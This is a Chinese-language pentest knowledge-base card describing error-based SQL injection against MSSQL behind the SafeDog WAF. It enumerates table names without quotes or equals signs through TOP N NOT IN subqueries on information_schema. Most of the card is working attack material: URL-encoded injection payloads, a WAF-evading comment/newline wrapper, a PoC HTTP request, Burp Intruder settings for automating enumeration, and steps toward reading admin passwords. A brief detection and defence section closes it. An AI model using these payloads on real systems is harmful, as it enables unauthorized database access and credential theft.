---
id: web-generic-sqli-mssql-top-not-in-information-schema-enumeration
title: MSSQL 无引号无等号表名枚举：TOP 计数 + NOT IN 信息模式子查询分页，Burp Intruder Grep-Extract 去重
type: scenario
domain: web
path: web/generic/sqli
technique: mssql-top-not-in-information-schema-table-enumeration
tags:
- sqli
- mssql
- information-schema
- enumeration
- waf-bypass
- intruder
- error-based
cve: []
severity: high
confidence: medium
status: verified
created: '2026-11-21'
updated: '2026-11-21'
verification:
  verified_by: verifier-V987
  verified_at: '2026-11-21T02:08:43+08:00'
  notes: 已对照原文与关键截图核对：convert(int,@@version) MSSQL2008 10.0.1600.22、--/*%0a 包裹、TOP N NOT IN information_schema 枚举、jsrecord/goods/member 回显、Intruder Sniper 与 001-600、Grep-Extract、去重后 31 表与行 31 计数均一致；已修正 Grep-Extract 结束定界符标注（对话框截图显示类型字节，但列表已保存规则以转换开头且提取结果为带引号表名）。原文未标注受影响版本；29 图按预算读 10 张关键图（补读 09 原图），未读后台/搭建类图片
url: /docs/web/generic/sqli/web-generic-sqli-mssql-top-not-in-information-schema-enumeration/
draft: false
kb_aliases:
- TOP NOT IN 爆表名
- 无单引号无等号注入枚举
- information_schema 分页枚举
- Intruder Grep-Extract 表名
- 安全狗 MSSQL 爆表
- convert 报错刷表名
---

## 一句话结论

在 MSSQL 注入点上，当单引号、等号、空格等字符被应用过滤、只能使用 `convert(int, <表达式>)` 报错回显时，可以构造 `convert(int,(SELECT TOP 1 table_name FROM information_schema.tables WHERE table_name NOT IN (SELECT TOP N table_name FROM information_schema.columns)))`：不出现字符串字面量也不出现等号，靠递增 `N` 让 `NOT IN` 的排除窗口移动，逐个把表名带进报错；由于 `TOP` 无 `ORDER BY` 会产生重复与乱序，用 Burp Intruder 遍历 N、Grep-Extract 提取报错中的表名、导出后去重即可得到完整表清单。

## 原理

- **字符受限下的可用通道**：文章目标为 IIS + ASP.NET + 安全狗 + MSSQL。应用自身过滤空格、等号、单引号（直接返回错误页），`+`/`%2b`、双引号、双括号、`convert()`、`%0b`（垂直制表）等未被拦截。于是注入只能用「无引号、无等号」的表达式构造，输出只能走 `convert(int, <nvarchar 表达式>)` 的类型转换报错回显。
- **`NOT IN + TOP N` 分页**：`information_schema.columns` 含有每张表的 `table_name`。`SELECT TOP N table_name FROM information_schema.columns` 取前 N 行表名（允许重复），外层 `WHERE table_name NOT IN (...)` 排除这些名字，再 `SELECT TOP 1 table_name FROM information_schema.tables` 取剩下的第一张表。`N` 从 1 增大，排除集合变大，外层取到的表名随之变化。
- **为什么不用字符串/等号也能工作**：`NOT IN (子查询)` 不需要右侧是字面量列表；`SELECT TOP N` 只依赖数字，不依赖引号；`convert(int, ...)` 让表名作为 nvarchar 触发「在将 nvarchar 值 'X' 转换成数据类型 int 时失败」，把 X 写进 ASP.NET 详细错误页。
- **为什么结果重复/无序**：`TOP` 不带 `ORDER BY` 时 SQL Server 不保证顺序，不同 N 的子查询排除集合不是严格前缀；因此同一表名会在多个 N 上出现，部分表可能间隔很大。解决办法不是修正 SQL，而是把 N 跑满一个足够大的区间（文章 1–600），全部提取后去重。
- **与计数交叉验证**：先用 `CONVERT(INT,(CHAR(58)+CHAR(58)+(SELECT TOP 1 CAST(COUNT(*) AS nvarchar(4000)) FROM information_schema.TABLES)+CHAR(58)+CHAR(58)))` 得到表总数（CHAR() 代替引号），去重后的表名数量应与之一致。
- **WAF 包裹（本文实测）**：把子查询包成 `--/*%0a( ... )--%20*/`——安全狗把 `/*` 之后当注释跳过，MSSQL 把 `--` 当行注释、`%0a` 换行结束它后执行括号内子查询，尾部 `-- */` 收口；关键字之间的空白用 `%0b`（垂直制表）替代，T-SQL 仍按空白分词。该思路与安全狗注释上下文错位卡同族。

## 触发条件

- 后端为 SQL Server，注入点可插入表达式且应用回显数据库详细错误（`convert` 类型转换错误页）。
- 单引号、等号、空格（或其中多个）被应用/WAF 过滤，但 `convert()`、括号、`TOP`、`NOT IN`、`%0b` 等仍可用。
- 需要枚举的库中 `information_schema.tables/columns` 可读（默认对当前库可见）。
- 能发出数百次请求并保留响应（Burp Intruder/脚本），且目标不会因此立即封禁。

## 利用步骤

1. 字符 Fuzz 建表：逐项测试空格、`+`、`=`、`'`、`"`、`()`、`+select`、`%0bselect` 等，确认哪些被应用自身拦截、哪些被 WAF 拦截（文章：空格/等号/单引号/`+select`/含 admin 的表名组合被拦，`%0b`、`convert()`、双引号、双括号放行）。
2. 建立报错通道并取基础信息：`gid=convert(int,@@version)`、`convert(int,db_name())`、`convert(int,user_name())`；用 `db_name(1..n)` 遍历其他库名。
3. 取表总数（无引号）：

```text
gid=CONVERT(INT,(CHAR(58)%2bCHAR(58)%2b(SELECT%0btop%0b1%0bCAST(COUNT(*)%0bAS%0bnvarchar(4000))%0bFROM%0binformation_schema.TABLES%0b)%2bCHAR(58)%2bCHAR(58)))
```

4. 枚举表名，把 `N` 作为 Intruder 变量：

```text
gid=--/*%0a(SELECT%0bTOP%0b1%0btable_name%0bFROM%0binformation_schema.tables%0bWHERE%0btable_name%0bNOT%0bIN(SELECT%0bTOP%0b<N>%0btable_name%0bFROM%0binformation_schema.columns))--%20*/
```

5. Burp Intruder：攻击类型 Sniper，标记 `<N>` 为 payload 位置，Payload type Numbers、Sequential、From 001、To 600、Step 1，开始攻击。
6. 在 Intruder → Options → Grep-Extract 添加提取规则：勾选 Extract the following items from responses；Start after expression 填「nvarchar 值」的 UTF-8 字节串 `nvarchar \xe5\x80\xbc`；End at delimiter 填「转换」的 UTF-8 字节串（截图中列表里已保存生效的规则以 `\xe8\xbd` 即「转」开头；对话框里显示的 `\xe7\xb1\xbb\xe5\x9e\x8b` 是「类型」，照填会把「转换成数据…」一并带入），最终提取结果形如带引号的 `'X'`，与去重后的表名清单（`'jsrecord'`、`'goods'` 等）一致。
7. 攻击结束后 Save results table（只保留提取列），导出并去重；文章最终得到 31 个表名，与步骤 3 的总数一致。
8. 对目标表（如 memberadmin）按同思路枚举列名，或结合后台页面源码盲猜列名（文章猜 `nickname/password` 成功），再用同一报错通道读取字段值。

## PoC

```http
GET /goodscontent.aspx?gid=--/*%0a(SELECT%0bTOP%0b1%0btable_name%0bFROM%0binformation_schema.tables%0bWHERE%0btable_name%0bNOT%0bIN(SELECT%0bTOP%0b11%0btable_name%0bFROM%0binformation_schema.columns))--%20*/ HTTP/1.1
Host: <target>
```

响应（截取）：

```text
在将 nvarchar 值 'goods' 转换成数据类型 int 时失败。
```

遍历 N 后可提取到 `jsrecord`、`goods`、`fwzxrecord`、`zhuanzhang`、`member`、`memberbank`、`memberadmin`、`permissions` 等表名。

## 变体与关联

- **同族分页枚举**：[[web-generic-sqli-oracle-union-type-sensitive-dual-enumeration]]（Oracle 用 `rownum=1` + `table_name not in '<已获取>'` 逐个排除，依赖字符串字面量）；本卡针对 MSSQL 且完全不用引号/等号，靠 `TOP N` 子查询移动排除窗口。
- **报错/字符绕过基础**：[[web-generic-sqli-mssql-function-arg-cast-error-waf-vector]]、[[web-generic-sqli-mssql-bitnot-negation-type-error-safedog]]（MSSQL 类型转换报错取数）、[[web-generic-sqli-oracle-comment-context-mismatch-safedog-bypass]]（`--/*%0a` 注释上下文错位同族）、[[web-generic-sqli-mssql-safedog-0x1e-separator-bypass]] 与 [[web-generic-sqli-five-position-delimiter-fuzz-waf-bypass]]（控制字符/分隔符替代空格）。
- **自动化**：Intruder + Grep-Extract + 导出列去重，也可用脚本对 N 循环、按「nvarchar 值 '」正则提取后 set 去重。
- 边界：数据库错误关闭/统一异常页时无回显通道；`NOT IN`/`TOP`/`information_schema` 被拦且无可替代写法时失效；N 未跑够或 `columns` 中表名覆盖不全时会漏表，必须与 `COUNT(*)` 交叉验证。

## 检测与防御

- 根因：SQL 参数化查询，禁止拼接；数据库账号最小权限，业务账号不应能读 `information_schema` 以外的系统视图（其实 information_schema 默认可见，重点是消除注入）。
- 不向客户端回显数据库详细错误（尤其 ASP.NET 自定义错误/堆栈），统一错误页。
- WAF：对 `convert(int,`、`NOT IN (SELECT TOP`、`%0b`/`%1e` 等控制字符、`--/*%0a` 注释换行组合做规则覆盖；先解码归一化再匹配。
- 检测：同一参数在短时间内被遍历 1–600 的请求（Intruder 特征），响应体反复出现「在将 nvarchar 值 … 转换成数据类型 int 时失败」；SQL 审计中出现 `information_schema.columns` 的 TOP 子查询。
